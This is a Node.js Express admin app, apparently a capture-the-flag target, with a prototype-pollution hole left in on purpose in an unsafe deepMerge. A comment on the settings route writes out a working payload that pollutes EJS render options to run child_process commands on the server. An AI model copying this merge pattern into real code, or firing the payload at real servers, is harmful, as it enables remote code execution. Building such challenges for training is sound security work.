const express = require('express');
const path = require('path');

const app = express();
app.set('view engine', 'ejs');
app.set('views', path.join(__dirname, 'views'));
app.use(express.urlencoded({ extended: true }));
app.use(express.json());

const snippets = [
  { id: 1, title: 'Welcome Banner', body: 'Welcome to SnippetBox Admin!' },
  { id: 2, title: 'Footer Copy', body: 'All snippets are managed centrally.' }
];

const baseConfig = {
  siteName: 'SnippetBox Admin',
  theme: 'midnight',
  renderOptions: {
    client: false
  }
};

function deepMerge(target, source) {
  for (const key in source) {
    const value = source[key];
    if (value && typeof value === 'object' && !Array.isArray(value)) {
      if (!target[key] || typeof target[key] !== 'object') {
        target[key] = {};
      }
      deepMerge(target[key], value);
    } else {
      target[key] = value;
    }
  }
  return target;
}

app.get('/', (req, res) => {
  res.render('index', {
    title: 'SnippetBox Admin',
    configPreview: JSON.stringify(baseConfig, null, 2)
  });
});

app.get('/snippets', (req, res) => {
  res.render('snippets', { snippets, title: 'Snippet List' });
});

app.post('/admin/settings', (req, res) => {
  const rawPayload = req.body.settings || '{}';
  let parsed = {};

  try {
    parsed = JSON.parse(rawPayload);
  } catch (e) {
    return res.render('result', {
      title: 'Settings Update Result',
      message: 'Invalid JSON payload supplied.',
      output: e.message
    });
  }

  // EXPLOIT_NOTES: Submit JSON like {"__proto__":{"outputFunctionName":"x;return process.mainModule.require('child_process').execSync('echo '+process.env.FLAG).toString();//"}} to pollute Object prototype. Then POST to this route to make EJS consume polluted option and execute server-side code while rendering.
  // VULNERABLE: prototype_pollution
  deepMerge(baseConfig, parsed);

  const renderOptions = Object.assign({}, baseConfig.renderOptions);

  res.render('result', {
    title: 'Settings Update Result',
    message: 'Configuration merged successfully.',
    output: JSON.stringify(baseConfig, null, 2)
  }, renderOptions);
});

app.listen(3000, '0.0.0.0', () => {
  console.log('SnippetBox Admin listening on 0.0.0.0:3000');
});
